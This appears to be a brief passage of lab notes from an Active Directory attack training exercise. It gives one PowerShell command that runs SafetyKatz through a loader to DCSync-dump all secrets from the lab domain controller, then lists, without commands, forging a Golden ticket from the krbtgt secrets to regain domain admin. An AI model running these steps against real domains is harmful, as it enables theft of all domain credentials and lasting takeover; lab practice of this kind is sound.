**Extract secrets from the domain controller of dollarcorp.**
```Powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /all /csv" "exit"
```

**Using the secrets of krbtgt account, create a Golden ticket.**


**Use the Golden ticket to (once again) get domain admin privileges from a machine.**